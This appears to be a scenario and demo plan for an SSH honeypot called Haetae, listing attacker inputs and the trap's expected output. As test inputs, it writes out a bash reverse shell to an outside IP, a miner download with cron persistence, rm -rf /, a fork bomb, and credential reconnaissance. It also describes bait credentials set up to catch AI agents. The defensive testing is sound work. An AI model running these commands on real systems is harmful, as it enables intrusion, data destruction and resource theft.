# Haetae honeypot attack scenarios

> Use: **development done criteria (tests) + demo script**. Run every attack **only inside a lab (Docker/VM)**.
> Common setup: lab server `prod-db-02` (really an Ubuntu 24.04 container), decoy account `backup` / password `backup123`, admin account `admin` (key auth only).
> Notation: `$` attacker input, `→` trap output, `[E]` event, `[D]` daemon, `[C]` CLI.

| # | Scenario | Attacker | Checks | Demo |
|---|---|---|---|---|
| S0 | Basic local behaviour | developer | C-mimicked commands, path sandbox | |
| S1 | Human break-in and recon | person | interactive mode, recon mimicry, hiding identity | ✅ |
| S2 | Earlier measurements | AI | AI signals | recorded |
| S3 | Lateral movement (breadcrumbs) | AI/person | internal decoy, key auth | ✅ |
| S4 | Bait username login attempt | person | bait username match, syslog alert | ✅ |
| S5 | Malware download, miner | person/AI | risky command mimicry, IOCs | |
| S6 | Probing for a honeypot | person | hiding identity | |
| S7 | Analysis → proposed response | admin | CLI analysis, FIX for review | ✅ |
| S8 | Safety (escape attempts) | person | no execution, tunnels and scp blocked | ✅ briefly |

---

## S0. Basic local behaviour
```
$ ./haetae-trap --local
→ Welcome to Ubuntu 22.04.4 LTS (GNU/Linux 5.15.0-91-generic x86_64)
→ backup@prod-db-02:~$
$ pwd                → /home/backup
$ ls -la             → decoy folder listing (real opendir/lstat)
$ cd /etc && cat hostname   → prod-db-02
$ cd ../../../..     → stops at / (cannot leave the fake root)
$ echo hi > a.txt && cat a.txt   → hi   (created only in the session decoy folder)
$ exit
```
Check: the real `/etc` and home folder are unchanged. Spool `spool/<session>.jsonl` has `session_start`, `cmd` ×6, `session_end`.

## S1. Human break-in and recon
```
$ ssh backup@lab               (password backup123)
→ banner + prompt                         [E] session_start ip=172.17.0.1 mode=interactive
$ whoami; id; uname -a         → backup / uid=1001(backup)... / Linux prod-db-02 5.15.0-91...
$ cat /etc/passwd              → fake passwd (backup shell = /bin/bash)
$ ps aux                       → profile processes (mysqld, nginx, cron) + itself as -bash
$ sudo -l                      → [sudo] password for backup: (no echo) → Sorry, try again.
                                                [E] sudo_pw value="P@ssw0rd!"
$ ls /var/backups              → bait backup file listing
```
Check: every reply within 1 s (C mimicry), 9 events; with the daemon running they show live on the dashboard.

## S2. AI signals (earlier measurements)

Earlier runs recorded the canary-notice reaction, input gaps and command shape. The dashboard uses these signals for the AI badge. [Measurements](honeypot-bench.md)

## S3. Lateral movement (breadcrumbs)
**Beforehand**: plant breadcrumbs in the home of `web`, an "already breached" real web server account (`make trap-demo` does this)
```
/home/web/.ssh/config         Host db-backup → HostName lab, User backup, IdentityFile ~/.ssh/id_backup
/home/web/.ssh/id_backup      key only for the decoy account (in backup's authorized_keys)
/home/web/deploy.sh           # TODO remove: ssh backup@db-backup 'pg_dump ...'
```
```
$ (as web) cat deploy.sh; cat .ssh/config
$ ssh db-backup                 → enters trap (key auth)   [E] session_start auth=key key_fp=SHA256:...
```
Check: no legitimate user would take this path → **the login itself is a HIGH alert**. Point: "caught the moment they move inward".

## S4. Bait username login attempt

The regression test appends an SSH login attempt for `app`, a username written in the bait, to a test log and checks for the `bait_account_attempt` event.

```
haetaed: HIGH session=20261212-... ip=172.17.0.1 BAIT ACCOUNT LOGIN ATTEMPT user=app from=172.17.0.1 (same IP)
```

When the username matches, the daemon links a session from the same IP first; without one, it links the latest session that recorded the match. A username match in the SSH log is evidence of a login attempt. Judging reuse of a bait password or token needs further evidence.

## S5. Malware download, miner
```
$ wget http://198.51.100.9/xmrig.tar.gz      → fake progress, empty file in the decoy folder   [E] download url=...
$ tar xzf xmrig.tar.gz && chmod +x xmrig && ./xmrig -o pool.example:3333
→ Segmentation fault (core dumped)
$ (crontab -l; echo "@reboot /tmp/xmrig") | crontab -    → recorded only   [E] intent=PERSIST
```
Check: zero real network requests (`ss` / packet capture); IOCs: URL, file name, pool address.

## S6. Probing for a honeypot (hiding-identity test)
| Attacker check | Expected output |
|---|---|
| `echo $SHELL; echo $0` | `/bin/bash` / `-bash` |
| `ls -l /proc/self/exe` | `... -> /usr/bin/bash` |
| `cat /proc/cpuinfo \| head` | decoy template values |
| `grep backup /etc/passwd` | `backup:x:1001:1001::/home/backup:/bin/bash` |
| Same command twice (`docker ps`) | identical output |
Check: the string `haetae-trap` appears in no output (automated `grep -r haetae` test).

## S7. Analysis → response (admin)
```
haetae> analyse today's attackers
 ▸ CALL trap_sessions 24
 ▸ CALL trap_replay 20261212-101500-812
 ▸ CALL trap_iocs 20261212-101500-812
 RISK: HIGH
 SUMMARY: 172.17.0.1 got into the decoy account with a weak password → hunted credentials → took the bait .env. Judged an AI agent.
 FINDINGS: - ATT&CK: Initial Access (Valid Accounts) → Discovery → Credential Access (Unsecured Credentials)
           - AI evidence: canary-notice reaction, command gaps 0.9±0.1 s, no typos
           - IOC: 172.17.0.1, canary 7f3a1c in the bait file accessed
 Proposed response (review before acting): consider blocking 172.17.0.1
```
Check: the proposed response is kept in the analysis reply and the report.

## S8. Safety (escape attempts)
| Attempt | Expected |
|---|---|
| `rm -rf / --no-preserve-root` | only the session decoy folder is affected; the real system is unchanged |
| `bash -i >& /dev/tcp/1.2.3.4/4444 0>&1` | not run, event `reverse_shell_attempt` |
| `ssh -L 8080:10.0.0.5:80 backup@lab -N` | sshd refuses forwarding |
| `scp evil.sh backup@lab:/tmp/` | ForceCommand sends it to trap, which records and exits |
| `:(){ :\|:& };:` (fork bomb) | mimicked only, no real fork (RLIMIT_NPROC as a second guard) |
| 1 MB input line | truncated, shell survives |

---

## Demo order (5 minutes)
1. (30 s) Dashboard: no sessions yet
2. (1 min) `sh demo/run.sh` replays a person and an AI agent → live command stream, 🤖 badge, bait theft on the dashboard
3. (1 min) Part of S1 by hand: `cat /etc/passwd`, `sudo -l` → realistic output, `--trace` shows opendir/lstat
4. (30 s) S8 `rm -rf /` in one line → real server unharmed
5. (1 min) **S7** CLI analysis → ATT&CK, AI verdict, IOCs → proposed response to review
6. (1 min) Measurement table: "in N of 10 runs the AI agent reported the bait credential as real"
